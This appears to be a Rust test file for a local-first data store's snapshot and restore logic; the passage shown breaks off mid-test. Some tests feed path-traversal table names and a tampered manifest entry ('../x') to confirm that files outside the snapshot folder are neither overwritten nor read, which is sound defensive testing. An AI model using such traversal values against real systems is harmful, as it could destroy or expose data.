// This file is part of Privatium
// crates/privatium-core/tests/snapshot.rs
// Author(s): Gabriel Mongefranco
// Created: 2026-09-02
// Last Modified: 2026-12-28
// Summary: spec/protocol.md §5 — the snapshot id and manifest, the three-tier read with real bytes
//          flipped on disk, when a snapshot does not apply, retention that never prunes the
//          oldest, verification, the weekly policy, and where the tier used is recorded.
// Notes: See README file for documentation and full license information.
//
// Copyright © 2026 Gabriel Mongefranco
//
// This program is free software: you can redistribute it and/or modify
// it under the terms of the GNU General Public License as published by
// the Free Software Foundation, either version 3 of the License, or (at your option) any later version.
//
// This program is distributed in the hope that it will be useful,
// but WITHOUT ANY WARRANTY; without even the implied warranty of
// MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE. See the
// GNU General Public License for more details.
//
// You should have received a copy of the GNU General Public License along
// with this program. If not, see <https://www.gnu.org/licenses/>.

// AGENTS.md, Style: unwrap() is permitted in tests, and a test that hides a failure
// behind `?` is worse than one that panics with a line number.
#![allow(clippy::unwrap_used, clippy::expect_used)]

mod common;

use std::collections::BTreeSet;
use std::fs;

use common::{
    APP, Fixture, HELLO_DDL, TYPED_DDL, at, commits_so_far, event, flip_byte, hand_append,
    ts_offset_secs,
};
use privatium_core::local::State;
use privatium_core::log::{AppLog, Durability};
use privatium_core::store::{
    self, LogRetention, Retention, Schema, SkipReason, Store, Tier, snapshot,
};
use privatium_core::{Error, Node};

/// Three events, spelled at a fixed instant so a snapshot named for a fixed week sees them.
const TS: &str = "2026-08-28T14:03:11.412Z";

fn seed_hello(fixture: &Fixture) {
    let dev = fixture.dev.clone();
    fixture.append(&event(
        1,
        1,
        TS,
        &dev,
        "profile",
        "a",
        Some(r#"{"display_name":"Gabriel"}"#),
    ));
    fixture.append(&event(
        2,
        2,
        TS,
        &dev,
        "profile",
        "b",
        Some(r#"{"display_name":"Ada"}"#),
    ));
    fixture.append(&event(3, 3, TS, &dev, "profile", "b", None));
}

/// The tail: written after the snapshot, causally after everything in it.
fn tail_hello(fixture: &Fixture) {
    let dev = fixture.dev.clone();
    let ts = ts_offset_secs(-30);
    fixture.append(&event(
        4,
        4,
        &ts,
        &dev,
        "profile",
        "c",
        Some(r#"{"display_name":"Grace"}"#),
    ));
    fixture.append(&event(
        5,
        5,
        &ts,
        &dev,
        "profile",
        "a",
        Some(r#"{"display_name":"Amended"}"#),
    ));
    fixture.append(&event(6, 6, &ts, &dev, "profile", "c", None));
    fixture.append(&event(
        7,
        7,
        &ts,
        &dev,
        "ghost",
        "g1",
        Some(r#"{"anything":1}"#),
    ));
    fixture.append(&event(8, 8, &ts, &dev, "ghost", "g1", None));
}

/// `^\d{4}-W\d{2}-[0-9a-z]{8}-\d+$`, by hand — no regex crate in the workspace.
fn is_snapshot_id(s: &str) -> bool {
    let parts: Vec<&str> = s.split('-').collect();
    parts.len() == 4
        && parts[0].len() == 4
        && parts[0].bytes().all(|b| b.is_ascii_digit())
        && parts[1].len() == 3
        && parts[1].starts_with('W')
        && parts[1][1..].bytes().all(|b| b.is_ascii_digit())
        && parts[2].len() == 8
        && parts[2]
            .bytes()
            .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit())
        && !parts[3].is_empty()
        && parts[3].bytes().all(|b| b.is_ascii_digit())
}

fn files_in(dir: &std::path::Path) -> BTreeSet<String> {
    fs::read_dir(dir)
        .unwrap()
        .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
        .collect()
}

fn count(node: &Node, sql: &str) -> i64 {
    node.store()
        .conn()
        .query_row(sql, [], |row| row.get(0))
        .unwrap()
}

// ---------------------------------------------------------------------------------------
// §5.1 and §5.2 — layout, id, manifest
// ---------------------------------------------------------------------------------------

/// `spec/protocol.md §5.1` — `<ISO-year>-W<week>-<dev>-<hi_lam>`, and the four files.
#[test]
fn test_spec_5_1_snapshot_id_format() {
    let fixture = Fixture::open(HELLO_DDL);
    seed_hello(&fixture);

    let snapshot = fixture.snapshot(at("2026-08-30T03:00:00Z"));
    let id = snapshot.id.to_string();
    assert!(is_snapshot_id(&id), "{id}");
    assert_eq!(id, format!("2026-W35-{}-3", fixture.dev));
    assert_eq!(snapshot.dir, fixture.snap_dir().join(&id));

    let expected: BTreeSet<String> = [
        "MANIFEST.json",
        "schema.sql",
        "profile.sqlite",
        "profile.csv",
    ]
    .into_iter()
    .map(str::to_owned)
    .collect();
    assert_eq!(files_in(&snapshot.dir), expected, "§5.1's layout, exactly");
    assert_eq!(
        files_in(&fixture.snap_dir()),
        BTreeSet::from([id.clone()]),
        "no .part left behind"
    );

    // Two digits, zero-padded, at the year boundary.
    let early = fixture.snapshot(at("2026-01-02T00:00:00Z"));
    assert!(
        early.id.to_string().starts_with("2026-W01-"),
        "{}",
        early.id
    );

    // The same id again replaces the directory rather than failing or duplicating.
    let again = fixture.snapshot(at("2026-08-30T04:00:00Z"));
    assert_eq!(again.id, snapshot.id);
    assert_eq!(files_in(&fixture.snap_dir()).len(), 2);
    assert!(snapshot::verify(&again.dir).unwrap().ok());
}

/// `spec/protocol.md §5.2` — the manifest, key for key, and nothing added.
#[test]
fn test_spec_5_2_manifest_shape() {
    let fixture = Fixture::open(HELLO_DDL);
    seed_hello(&fixture);
    let snapshot = fixture.snapshot(at("2026-08-30T03:00:00.000Z"));

    let text = fs::read_to_string(snapshot.dir.join("MANIFEST.json")).unwrap();
    let json: serde_json::Value = serde_json::from_str(&text).unwrap();

    let keys: BTreeSet<&str> = json
        .as_object()
        .unwrap()
        .keys()
        .map(String::as_str)
        .collect();
    let expected: BTreeSet<&str> = [
        "v",
        "snapshot_id",
        "app",
        "created",
        "hi_lam",
        "hi_seq",
        "engine",
        "csv_format",
        "tables",
    ]
    .into_iter()
    .collect();
    assert_eq!(keys, expected, "§5.2 names these keys and no others");

    // In the example's order, checked on the text since a parsed object forgets it.
    let mut cursor = 0;
    for key in [
        "\"v\"",
        "\"snapshot_id\"",
        "\"app\"",
        "\"created\"",
        "\"hi_lam\"",
        "\"hi_seq\"",
        "\"engine\"",
        "\"csv_format\"",
        "\"tables\"",
    ] {
        let found = text[cursor..]
            .find(key)
            .unwrap_or_else(|| panic!("{key} missing or out of order"));
        cursor += found + key.len();
    }

    assert_eq!(json["v"], 1);
    assert_eq!(json["snapshot_id"], snapshot.id.to_string());
    assert_eq!(json["app"], APP);
    assert_eq!(json["created"], "2026-08-30T03:00:00.000Z");
    assert_eq!(json["hi_lam"], 3);
    assert_eq!(json["csv_format"], 2);
    assert_eq!(
        json["hi_seq"],
        serde_json::json!({ fixture.dev.clone(): 3 })
    );

    let engine = json["engine"].as_str().unwrap();
    let version = engine
        .strip_prefix("sqlite ")
        .unwrap_or_else(|| panic!("{engine}"));
    assert!(
        version.starts_with(|c: char| c.is_ascii_digit()),
        "{engine}: no leading v"
    );

    let tables = json["tables"].as_array().unwrap();
    assert_eq!(tables.len(), 1);
    let table_keys: BTreeSet<&str> = tables[0]
        .as_object()
        .unwrap()
        .keys()
        .map(String::as_str)
        .collect();
    assert_eq!(
        table_keys,
        ["name", "rows", "sqlite_sha256", "csv_sha256"]
            .into_iter()
            .collect()
    );
    assert_eq!(tables[0]["name"], "profile");
    assert_eq!(tables[0]["rows"], 1, "b was deleted; a remains");
    for key in ["sqlite_sha256", "csv_sha256"] {
        let sha = tables[0][key].as_str().unwrap();
        assert_eq!(sha.len(), 64, "{key}");
        assert!(
            sha.bytes()
                .all(|b| b.is_ascii_hexdigit() && !b.is_ascii_uppercase()),
            "{key}: {sha}"
        );
    }

    // schema.sql: the storage types with the declared type beside each, the key and
    // nothing else — the table a tier loads into.
    let ddl = fs::read_to_string(snapshot.dir.join("schema.sql")).unwrap();
    assert!(
        ddl.contains(
            "CREATE TABLE \"profile\" (id TEXT PRIMARY KEY, \"display_name\" TEXT /* VARCHAR */);"
        ),
        "{ddl}"
    );
    assert!(!ddl.contains("NOT NULL"), "{ddl}");
}

/// A snapshot of an app nobody has written to is legal and empty; so is one of a
/// schema-less app, which has no tables to export.
#[test]
fn test_an_empty_or_schemaless_app_snapshots_cleanly() {
    let fixture = Fixture::open(HELLO_DDL);
    let snapshot = fixture.snapshot(at("2026-08-30T03:00:00Z"));
    assert_eq!(snapshot.manifest.hi_lam, 0);
    assert!(snapshot.manifest.hi_seq.is_empty());
    assert_eq!(snapshot.manifest.tables[0].rows, 0);
    assert!(snapshot::verify(&snapshot.dir).unwrap().ok());

    let sketch = Fixture::open("");
    let snapshot = sketch.snapshot(at("2026-08-30T03:00:00Z"));
    assert!(snapshot.manifest.tables.is_empty());
    assert_eq!(
        files_in(&snapshot.dir),
        ["MANIFEST.json", "schema.sql"]
            .into_iter()
            .map(str::to_owned)
            .collect()
    );
}

/// A store over a schema whose one table is named `name`, built by hand the way an
/// embedder may build one (`Store::open_with`), because `Schema::parse` refuses any name
/// that is not a plain identifier.
fn fixture_with_table_named(root: tempfile::TempDir, name: &str) -> Fixture {
    fixture_with_schema(root, |schema| schema.tables[0].name = name.to_owned())
}

/// A store over [`ONE_TABLE_DDL`]'s schema after `edit` has changed it by hand.
fn fixture_with_schema(root: tempfile::TempDir, edit: impl FnOnce(&mut Schema)) -> Fixture {
    let node = Node::open(root.path()).unwrap();
    let dev = node.id().as_str().to_owned();
    let state = State::load(&node.paths().local_state()).unwrap();
    let (_log, _) = AppLog::open(node.paths(), APP, node.id(), Durability::Os, &state).unwrap();
    let mut schema = Schema::parse(ONE_TABLE_DDL).unwrap();
    edit(&mut schema);
    let store = Store::open_with(node.paths(), APP, schema).unwrap();
    Fixture {
        root,
        node,
        store,
        dev,
    }
}

const ONE_TABLE_DDL: &str = "CREATE TABLE t (id VARCHAR PRIMARY KEY, v VARCHAR);";

/// `spec/protocol.md §5.1` — a table name that is not one path component is never joined
/// to the snapshot folder. An absolute name would replace the folder and a `..` would
/// leave it, and the CSV writer truncates whatever file it is pointed at.
#[test]
fn test_spec_5_1_a_table_name_that_is_not_one_path_component_is_never_written() {
    for case in ["absolute", "parent", "nested"] {
        let root = tempfile::tempdir().unwrap();
        let victim_dir = root.path().join("victim");
        fs::create_dir_all(&victim_dir).unwrap();
        let victim = victim_dir.join("budget.csv");
        fs::write(&victim, "precious,data\n").unwrap();
        let name = match case {
            "absolute" => victim_dir.join("budget").display().to_string(),
            // `snap/<id>.part/` is four folders below the data root.
            "parent" => "../../../../victim/budget".to_owned(),
            _ => "nested/budget".to_owned(),
        };

        let fixture = fixture_with_table_named(root, &name);
        let error = fixture
            .store
            .snapshot(fixture.node.id(), at("2026-08-30T03:00:00Z"))
            .unwrap_err()
            .to_string();
        assert!(error.contains("budget"), "{case}: {error}");
        assert!(error.contains("Rename the table"), "{case}: {error}");
        assert_eq!(
            fs::read_to_string(&victim).unwrap(),
            "precious,data\n",
            "{case}: a file outside the snapshot folder was overwritten"
        );
        assert!(!victim_dir.join("budget.sqlite").exists(), "{case}");
        let snap = fixture.snap_dir();
        assert!(
            !snap.exists() || files_in(&snap).is_empty(),
            "{case}: a snapshot was started"
        );
    }
}

/// A snapshot that stops part-way removes the folder it was writing. Nothing else would:
/// the listing and the pruner both pass over a `.part` name, and the next attempt
/// usually writes under a different id, so each failure would keep its bytes for good.
#[test]
fn test_a_snapshot_that_fails_leaves_no_part_folder() {
    // Two columns of one name: the table's own SQLite file cannot be created.
    let fixture = fixture_with_schema(tempfile::tempdir().unwrap(), |schema| {
        let twin = schema.tables[0].columns[0].clone();
        schema.tables[0].columns.push(twin);
    });
    let dev = fixture.dev.clone();
    fixture.append(&event(1, 1, TS, &dev, "t", "a", Some(r#"{"v":"x"}"#)));

    fixture
        .store
        .snapshot(fixture.node.id(), at("2026-08-30T03:00:00Z"))
        .unwrap_err();
    assert_eq!(
        files_in(&fixture.snap_dir()),
        BTreeSet::new(),
        "the failed snapshot left its files behind"
    );
}

/// A `.part` folder left by a process that was stopped mid-write is removed by the next
/// snapshot, whatever id it carries. A folder the writer could not have made is left.
#[test]
fn test_the_next_snapshot_removes_a_part_folder_left_behind() {
    let fixture = Fixture::open(HELLO_DDL);
    seed_hello(&fixture);
    let snap = fixture.snap_dir();
    let leftover = snap.join(format!("2026-W01-{}-9000.part", fixture.dev));
    fs::create_dir_all(&leftover).unwrap();
    fs::write(leftover.join("profile.csv"), "id,display_name\n").unwrap();
    let not_ours = snap.join("notes.part");
    fs::create_dir_all(&not_ours).unwrap();

    let snapshot = fixture.snapshot(at("2026-08-30T03:00:00Z"));
    assert!(!leftover.exists(), "the leftover folder is still there");
    assert_eq!(
        files_in(&snap),
        BTreeSet::from([snapshot.id.to_string(), "notes.part".to_owned()])
    );
}

/// A snapshot that a write was replacing when the process stopped is put back by the next
/// write. The writer moves the old folder to `<id>.old` before it renames the new one into
/// place, so a crash between the two renames still leaves the old snapshot on disk.
#[test]
fn test_a_snapshot_set_aside_for_replacement_is_put_back_by_the_next_write() {
    let fixture = Fixture::open(HELLO_DDL);
    seed_hello(&fixture);
    let first = fixture.snapshot(at("2026-08-30T03:00:00Z"));
    let snap = fixture.snap_dir();
    let set_aside = snap.join(format!("{}.old", first.id));
    fs::rename(&first.dir, &set_aside).unwrap();

    let dev = fixture.dev.clone();
    fixture.append(&event(
        4,
        4,
        TS,
        &dev,
        "profile",
        "c",
        Some(r#"{"display_name":"Grace"}"#),
    ));
    let second = fixture.snapshot(at("2026-08-30T03:00:00Z"));
    assert_ne!(second.id, first.id);
    assert_eq!(
        files_in(&snap),
        BTreeSet::from([first.id.to_string(), second.id.to_string()]),
        "the snapshot that was being replaced was not put back"
    );
    assert!(snapshot::verify(&first.dir).unwrap().ok());
}

/// A second snapshot of the same log state, here after a `schema.sql` change, replaces
/// the first under the same id and leaves no other folder behind.
#[test]
fn test_a_snapshot_with_the_same_id_replaces_the_old_one_whole() {
    let fixture = Fixture::open(HELLO_DDL);
    seed_hello(&fixture);
    let first = fixture.snapshot(at("2026-08-30T03:00:00Z"));

    let widened = "CREATE TABLE profile (
        id           VARCHAR PRIMARY KEY,
        display_name VARCHAR NOT NULL,
        nickname     VARCHAR
    );";
    let fixture = fixture.reopen(widened);
    let second = fixture.snapshot(at("2026-08-30T03:00:00Z"));
    assert_eq!(second.id, first.id);
    assert_eq!(
        files_in(&fixture.snap_dir()),
        BTreeSet::from([first.id.to_string()])
    );
    let ddl = fs::read_to_string(second.dir.join(snapshot::SCHEMA_FILE)).unwrap();
    assert!(ddl.contains("nickname"), "{ddl}");
    assert!(snapshot::verify(&second.dir).unwrap().ok());
}

/// `spec/protocol.md §5.1` — a manifest is a file anyone can edit, so a table name in it
/// that points outside the snapshot folder is not followed: verification reports it and a
/// restore reads no file for it, and uses the replay.
#[test]
fn test_spec_5_1_a_manifest_name_outside_the_snapshot_folder_is_not_read() {
    let fixture = Fixture::open(ONE_TABLE_DDL);
    let dev = fixture.dev.clone();
    fixture.append(&event(1, 1, TS, &dev, "t", "a", Some(r#"{"v":"inside"}"#)));
    let snapshot = fixture.snapshot(jiff::Timestamp::now());

    // Move the table's two files one folder up and point the manifest at them there.
    let snap = fixture.snap_dir();
    fs::rename(snapshot.dir.join("t.sqlite"), snap.join("x.sqlite")).unwrap();
    fs::rename(snapshot.dir.join("t.csv"), snap.join("x.csv")).unwrap();
    let manifest_path = snapshot.dir.join("MANIFEST.json");
    let text = fs::read_to_string(&manifest_path).unwrap();
    let edited = text.replace("\"name\": \"t\"", "\"name\": \"../x\"");
    assert_ne!(edited, text, "{text}");
    fs::write(&manifest_path, edited).unwrap();

    let error = snapshot::verify(&snapshot.dir).unwrap_err().to_string();
    assert!(error.contains("../x"), "{error}");

    // A store whose schema declares that same name reads neither file.
    let mut fixture = fixture_with_table_named(fixture.release(), "../x");
    fs::write(
        snapshot.dir.join("schema.sql"),
        snapshot::render_ddl(fixture.store.schema()),
    )
    .unwrap();
    let predicted = fixture.store.restore_dry_run(&store::cutoff_now()).unwrap();
    assert_eq!(predicted.tier, Tier::Replay, "{predicted:?}");
    let restored = fixture.restore();
    assert_eq!(restored.tier, Tier::Replay, "{restored:?}");
    assert_eq!(restored.skipped.len(), 2, "{restored:?}");
    assert!(
        restored.skipped.iter().all(|skipped| matches!(
            &skipped.reason,
            SkipReason::Unreadable { table, .. } if table == "../x"
        )),
        "{restored:?}"
    );
}

// ---------------------------------------------------------------------------------------
// §5.3 — the three tiers
// ---------------------------------------------------------------------------------------

/// `spec/protocol.md §5.3` tier 1 — the snapshot's SQLite file plus the log tail equals
/// the full replay, tombstones included, across a restart.
#[test]
fn test_spec_5_3_tier1_sqlite() {
    let fixture = Fixture::open(HELLO_DDL);
    seed_hello(&fixture);
    let snapshot = fixture.snapshot(jiff::Timestamp::now());
    tail_hello(&fixture);

    let (mut fixture, restored) = fixture.reopen_restoring(HELLO_DDL);
    assert_eq!(restored.tier, Tier::Sqlite, "{restored:?}");
    assert_eq!(
        restored.snapshot.as_deref(),
        Some(snapshot.id.to_string().as_str())
    );
    assert!(restored.skipped.is_empty(), "{restored:?}");
    assert!(!restored.unexpected());
    assert_eq!(fixture.store.restore_tier(), Some(Tier::Sqlite));

    let restored_digests = fixture.digests("profile");
    assert_eq!(
        fixture.cell("profile", "a", "display_name"),
        "Amended",
        "the tail's amendment"
    );
    assert_eq!(
        fixture.cell("profile", "b", "display_name"),
        "<MISSING>",
        "deleted before the snapshot"
    );
    assert_eq!(
        fixture.cell("profile", "c", "display_name"),
        "<MISSING>",
        "put and deleted in the tail"
    );
    assert!(
        fixture.store.is_tombstoned("ghost", "g1").unwrap(),
        "an undeclared table's tombstone"
    );

    fixture.rematerialize();
    assert_eq!(
        fixture.digests("profile"),
        restored_digests,
        "tier 1 and the replay disagree"
    );
}

/// `§5.3` tier 1 — the snapshot's SQLite file is opened where it is, whatever the folder
/// above it is called. In a `file:` address a `#` ends the file name and a `%` starts an
/// escape, so a data folder named with either would lose tier 1, and a `#` would also
/// create an empty file beside the data folder, named by the text before the `#`.
#[test]
fn test_tier1_reads_a_data_folder_named_with_a_hash_or_a_percent_sign() {
    for prefix in ["family #2 ", "half 50%41 ", "both %23 #x "] {
        let outer = tempfile::tempdir().unwrap();
        let root = tempfile::Builder::new()
            .prefix(prefix)
            .tempdir_in(outer.path())
            .unwrap();
        let fixture = Fixture::open_in(root, HELLO_DDL);
        seed_hello(&fixture);
        fixture.snapshot(jiff::Timestamp::now());
        tail_hello(&fixture);

        let (mut fixture, restored) = fixture.reopen_restoring(HELLO_DDL);
        assert_eq!(restored.tier, Tier::Sqlite, "{prefix:?}: {restored:?}");
        assert!(restored.skipped.is_empty(), "{prefix:?}: {restored:?}");
        assert_eq!(
            files_in(outer.path()).len(),
            1,
            "{prefix:?}: a file was created beside the data folder: {:?}",
            files_in(outer.path())
        );
        let digests = fixture.digests("profile");
        fixture.rematerialize();
        assert_eq!(fixture.digests("profile"), digests, "{prefix:?}");
    }
}

/// `§5.3` tier 1 — after the snapshot's tables are loaded, the tombstones, the ranks, the
/// indexes and the views are written in one more transaction, as the replay writes them.
/// Each statement committed on its own writes and flushes a journal file, one per row,
/// and the node holds its lock for all of them.
#[test]
fn test_spec_5_3_tier1_loads_and_finishes_in_two_commits() {
    let fixture = Fixture::open(HELLO_DDL);
    seed_hello(&fixture);
    fixture.snapshot(jiff::Timestamp::now());
    tail_hello(&fixture);
    let (mut fixture, _) = fixture.reopen_restoring(HELLO_DDL);

    let before = commits_so_far(fixture.store.path());
    let restored = fixture.restore();
    let after = commits_so_far(fixture.store.path());
    assert_eq!(restored.tier, Tier::Sqlite, "{restored:?}");
    assert_eq!(
        after - before,
        2,
        "the load and the finish, one commit each"
    );
    assert!(fixture.store.is_tombstoned("ghost", "g1").unwrap());
    assert_eq!(fixture.cell("profile", "a", "display_name"), "Amended");
}

/// `spec/cli.md §7` — the prediction `restore --dry-run` prints with no node open agrees
/// with the store's own, and on a data folder that does not exist it predicts the full
/// replay and creates nothing.
#[test]
fn test_spec_cli_7_prediction_without_a_node_agrees_and_creates_nothing() {
    let fixture = Fixture::open(HELLO_DDL);
    seed_hello(&fixture);
    let snapshot = fixture.snapshot(jiff::Timestamp::now());
    tail_hello(&fixture);
    flip_byte(&snapshot.dir.join("profile.sqlite"));

    let own = fixture.store.restore_dry_run(&store::cutoff_now()).unwrap();
    let schema = Schema::parse(HELLO_DDL).unwrap();
    let predicted = store::predict_restore(fixture.node.paths(), APP, schema.clone()).unwrap();
    assert_eq!(predicted, own);
    assert_eq!(predicted.tier, Tier::Csv, "{predicted:?}");

    let missing = fixture.root.path().join("not-yet");
    let paths = privatium_core::Paths::rooted(&missing);
    let predicted = store::predict_restore(&paths, APP, schema).unwrap();
    assert_eq!(predicted.tier, Tier::Replay, "{predicted:?}");
    assert!(
        predicted
            .skipped
            .iter()
            .all(|skipped| skipped.reason == SkipReason::NoSnapshot),
        "{predicted:?}"
    );
    assert!(
        !missing.exists(),
        "a prediction created {}",
        missing.display()
    );
}

/// `§5.3` tier 2 — the SQLite file with a real byte flipped fails its SHA-256 and CSV
/// plus `schema.sql` plus the tail takes over, with the same result.
#[test]
fn test_spec_5_3_tier2_on_sqlite_corruption() {
    let fixture = Fixture::open(HELLO_DDL);
    seed_hello(&fixture);
    let snapshot = fixture.snapshot(jiff::Timestamp::now());
    tail_hello(&fixture);
    flip_byte(&snapshot.dir.join("profile.sqlite"));

    // The dry run predicts it without touching a table.
    let plan = fixture.store.restore_dry_run(&store::cutoff_now()).unwrap();
    assert_eq!(plan.tier, Tier::Csv, "{plan:?}");

    let (mut fixture, restored) = fixture.reopen_restoring(HELLO_DDL);
    assert_eq!(restored.tier, Tier::Csv, "{restored:?}");
    assert_eq!(restored.skipped.len(), 1);
    assert_eq!(restored.skipped[0].tier, Tier::Sqlite);
    assert!(
        matches!(
            &restored.skipped[0].reason,
            SkipReason::ChecksumMismatch { table, file } if table == "profile" && file == "profile.sqlite"
        ),
        "{restored:?}"
    );
    assert!(!restored.unexpected());

    let restored_digests = fixture.digests("profile");
    fixture.rematerialize();
    assert_eq!(
        fixture.digests("profile"),
        restored_digests,
        "tier 2 and the replay disagree"
    );
}

/// `§5.3` tier 3 — both files bad, so the full replay, and reported as an unexpected fall
/// through (`spec/cli.md §7`).
#[test]
fn test_spec_5_3_tier3_on_csv_corruption() {
    let fixture = Fixture::open(HELLO_DDL);
    seed_hello(&fixture);
    let snapshot = fixture.snapshot(jiff::Timestamp::now());
    tail_hello(&fixture);
    flip_byte(&snapshot.dir.join("profile.sqlite"));
    flip_byte(&snapshot.dir.join("profile.csv"));

    let (fixture, restored) = fixture.reopen_restoring(HELLO_DDL);
    assert_eq!(restored.tier, Tier::Replay, "{restored:?}");
    assert!(restored.unexpected(), "{restored:?}");
    assert_eq!(restored.skipped.len(), 2);
    assert!(
        restored
            .skipped
            .iter()
            .all(|s| matches!(s.reason, SkipReason::ChecksumMismatch { .. }))
    );
    assert_eq!(fixture.cell("profile", "a", "display_name"), "Amended");
    assert_eq!(fixture.count("profile"), 1);
}

/// `spec/app-contract.md §4.5` — a snapshot of an older `schema.sql` does not apply;
/// the replay rebuilds with the new column NULL, and nothing calls that a failure.
#[test]
fn test_spec_5_3_stale_schema_falls_to_replay() {
    let fixture = Fixture::open(HELLO_DDL);
    seed_hello(&fixture);
    fixture.snapshot(jiff::Timestamp::now());

    let widened = "CREATE TABLE profile (
        id           VARCHAR PRIMARY KEY,
        display_name VARCHAR NOT NULL,
        nickname     VARCHAR
    );";
    let (fixture, restored) = fixture.reopen_restoring(widened);
    assert_eq!(restored.tier, Tier::Replay, "{restored:?}");
    assert!(restored.snapshot.is_some());
    assert!(
        restored
            .skipped
            .iter()
            .all(|s| s.reason == SkipReason::SchemaChanged),
        "{restored:?}"
    );
    assert!(!restored.unexpected());
    assert_eq!(fixture.cell("profile", "a", "nickname"), "<NULL>");
}

/// `§5.3`'s first applicability condition — an event the snapshot never saw whose `lam` is
/// not above `hi_lam` (`§4.1`'s cross-device case, or a hand-written line) cannot be
/// merged against snapshot rows that carry no `(lam, ts, dev)`. The replay is the answer,
/// and it is `§4.5`'s answer.
#[test]
fn test_spec_5_3_non_causal_tail_falls_to_replay() {
    let fixture = Fixture::open(HELLO_DDL);
    seed_hello(&fixture);
    fixture.snapshot(jiff::Timestamp::now());

    // seq 4 is past hi_seq, but lam 2 is not past hi_lam 3.
    let dev = fixture.dev.clone();
    fixture.append(&event(
        4,
        2,
        &ts_offset_secs(-30),
        &dev,
        "profile",
        "a",
        Some(r#"{"display_name":"older lam, newer seq"}"#),
    ));

    let (mut fixture, restored) = fixture.reopen_restoring(HELLO_DDL);
    assert_eq!(restored.tier, Tier::Replay, "{restored:?}");
    assert!(
        restored
            .skipped
            .iter()
            .all(|s| s.reason == SkipReason::TailNotCausal { events: 1 }),
        "{restored:?}"
    );
    assert!(!restored.unexpected());
    // §4.5: lam 2 beats lam 1 for `a`, whatever a snapshot thought.
    assert_eq!(
        fixture.cell("profile", "a", "display_name"),
        "older lam, newer seq"
    );
    let digests = fixture.digests("profile");
    fixture.rematerialize();
    assert_eq!(fixture.digests("profile"), digests);
}

/// `§5.2` — an event `§4.4` holds back for its date is not in the snapshot, so the marks
/// stop below it. Marks that covered it would keep it out of the tail for good: once the
/// clock reaches the event, tier 1 would build a table without a row the replay holds.
#[test]
fn test_spec_5_2_a_snapshot_stops_below_an_event_held_back_for_its_date() {
    let mut fixture = Fixture::open(HELLO_DDL);
    let dev = fixture.dev.clone();
    let now = jiff::Timestamp::now();
    let recent = ts_offset_secs(-60);
    fixture.append(&event(
        1,
        1,
        &recent,
        &dev,
        "profile",
        "a",
        Some(r#"{"display_name":"before"}"#),
    ));
    fixture.append(&event(
        2,
        2,
        &ts_offset_secs(48 * 60 * 60),
        &dev,
        "profile",
        "held",
        Some(r#"{"display_name":"dated two days ahead"}"#),
    ));
    fixture.append(&event(
        3,
        3,
        &recent,
        &dev,
        "profile",
        "b",
        Some(r#"{"display_name":"after"}"#),
    ));

    let snapshot = fixture.snapshot(now);
    assert_eq!(snapshot.manifest.hi_lam, 1, "{:?}", snapshot.manifest);
    assert_eq!(
        snapshot.manifest.hi_seq.get(dev.as_str()),
        Some(&1),
        "{:?}",
        snapshot.manifest
    );
    assert_eq!(
        snapshot.manifest.tables[0].rows, 1,
        "only what the marks cover"
    );

    // Today the event is still held back, and the snapshot plus the tail is the replay.
    let restored = fixture.restore();
    assert_eq!(restored.tier, Tier::Sqlite, "{restored:?}");
    assert_eq!(fixture.cell("profile", "held", "display_name"), "<MISSING>");
    assert_eq!(fixture.cell("profile", "b", "display_name"), "after");
    let today = fixture.digests("profile");
    fixture.rematerialize();
    assert_eq!(fixture.digests("profile"), today);

    // Three days on the event is due, and the same snapshot must still give the replay.
    let later = store::cutoff_from(now + jiff::SignedDuration::from_hours(72));
    let restored = fixture.store.restore(&later).unwrap();
    assert_eq!(restored.tier, Tier::Sqlite, "{restored:?}");
    assert_eq!(
        fixture.cell("profile", "held", "display_name"),
        "dated two days ahead",
        "the event came due and the snapshot kept it out"
    );
    let from_snapshot = fixture.digests("profile");
    fixture.store.materialize(&later).unwrap();
    assert_eq!(
        fixture.digests("profile"),
        from_snapshot,
        "tier 1 and the replay disagree"
    );
}

/// `§5.3`'s second condition and `§5`'s "snapshots carry no authority" — a log replaced by
/// an older copy is replayed as it is; the snapshot does not resurrect what the log lost.
#[test]
fn test_spec_5_3_log_behind_snapshot_falls_to_replay() {
    let fixture = Fixture::open(HELLO_DDL);
    seed_hello(&fixture);
    fixture.snapshot(jiff::Timestamp::now());

    // An owner restores an older copy of the log: two lines instead of three.
    let path = fixture.log_path();
    let text = fs::read_to_string(&path).unwrap();
    let older: String = text.lines().take(2).map(|l| format!("{l}\n")).collect();
    fs::write(&path, older).unwrap();

    let (fixture, restored) = fixture.reopen_restoring(HELLO_DDL);
    assert_eq!(restored.tier, Tier::Replay, "{restored:?}");
    let dev = fixture.dev.clone();
    assert!(
        restored.skipped.iter().all(|s| s.reason
            == SkipReason::LogBehindSnapshot {
                dev: dev.clone(),
                have: 2,
                claimed: 3
            }),
        "{restored:?}"
    );
    assert!(!restored.unexpected());
    assert_eq!(
        fixture.cell("profile", "b", "display_name"),
        "Ada",
        "the third line's del is gone with the log"
    );
}

/// `spec/data-dictionary.md §2.1` through tier 2 — every type survives CSV, including the
/// values a CSV writer gets wrong: commas and quotes inside list elements, an empty string
/// that is not a NULL, a newline inside a value.
#[test]
fn test_spec_2_1_typed_columns_survive_csv() {
    let fixture = Fixture::open(TYPED_DDL);
    let dev = fixture.dev.clone();
    let ts = ts_offset_secs(-60);
    let full = serde_json::json!({
        "name": "line one\nline \"two\", with comma",
        "copay_amount": "12.34",
        "count": "9007199254740993",
        "ok": true,
        "filled_on": "2026-08-28",
        "seen_at": "2026-08-28T14:03:11.412Z",
        "tags": ["a,b", "q't", "[br]", "", "NULL", "sp ace"],
    });
    fixture.append(&event(
        1,
        1,
        &ts,
        &dev,
        "thing",
        "full",
        Some(&full.to_string()),
    ));
    fixture.append(&event(
        2,
        2,
        &ts,
        &dev,
        "thing",
        "empty",
        Some(r#"{"name":"","tags":[]}"#),
    ));
    fixture.append(&event(3, 3, &ts, &dev, "thing", "nulls", Some("{}")));
    let snapshot = fixture.snapshot(jiff::Timestamp::now());
    flip_byte(&snapshot.dir.join("thing.sqlite"));

    let (mut fixture, restored) = fixture.reopen_restoring(TYPED_DDL);
    assert_eq!(restored.tier, Tier::Csv, "{restored:?}");

    assert_eq!(
        fixture.cell("thing", "full", "name"),
        "line one\nline \"two\", with comma"
    );
    assert_eq!(fixture.cell("thing", "full", "copay_amount"), "12.34");
    assert_eq!(fixture.cell("thing", "full", "count"), "9007199254740993");
    assert_eq!(fixture.cell("thing", "full", "ok"), "1");
    assert_eq!(fixture.cell("thing", "full", "filled_on"), "2026-08-28");
